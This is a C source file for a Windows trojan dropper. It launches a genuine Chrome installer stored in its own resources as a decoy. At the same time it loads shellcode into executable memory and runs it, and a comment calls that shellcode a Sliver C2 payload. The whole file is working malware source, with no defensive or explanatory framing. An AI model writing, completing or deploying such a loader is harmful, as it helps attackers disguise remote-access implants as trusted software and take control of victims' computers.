#include <windows.h>
#include <stdio.h>
#include "shellcode.h" // Generated via xxd -i shellcode.bin > shellcode.h

#define IDR_CHROME 101

// Function to run the shellcode in memory
DWORD WINAPI RunShellcode(LPVOID lpParam) {
    // shellcode_bin and shellcode_bin_len are automatically created by xxd from shellcode.bin
    LPVOID mem = VirtualAlloc(NULL, shellcode_bin_len, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    if (mem != NULL) {
        RtlMoveMemory(mem, shellcode_bin, shellcode_bin_len);
        ((void(*)())mem)();
    }
    return 0;
}

// Function to drop and launch the real Chrome installer
void LaunchRealInstaller() {
    HRSRC hRes = FindResource(NULL, MAKEINTRESOURCE(IDR_CHROME), RT_RCDATA);
    if (!hRes) return;
    
    HGLOBAL hData = LoadResource(NULL, hRes);
    if (!hData) return;
    
    LPVOID pData = LockResource(hData);
    DWORD dwSize = SizeofResource(NULL, hRes);
    if (pData == NULL || dwSize == 0) return;

    char tempPath[MAX_PATH];
    GetTempPathA(MAX_PATH, tempPath);
    strcat(tempPath, "ChromeSetup.exe");

    HANDLE hFile = CreateFileA(tempPath, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (hFile != INVALID_HANDLE_VALUE) {
        DWORD written;
        WriteFile(hFile, pData, dwSize, &written, NULL);
        CloseHandle(hFile);

        // Execute the real installer
        STARTUPINFOA si = { sizeof(si) };
        PROCESS_INFORMATION pi;
        CreateProcessA(tempPath, NULL, NULL, NULL, FALSE, 0, NULL, NULL, &si, &pi);
        CloseHandle(pi.hProcess);
        CloseHandle(pi.hThread);
    }
}

int main() {
    // 1. Launch the real Chrome installer
    LaunchRealInstaller();

    // 2. Execute the Sliver C2 payload thread
    HANDLE hThread = CreateThread(NULL, 0, (LPTHREAD_START_ROUTINE)RunShellcode, NULL, 0, NULL);

    // Keep the process alive for the payload thread
    WaitForSingleObject(hThread, INFINITE);
    return 0;
}
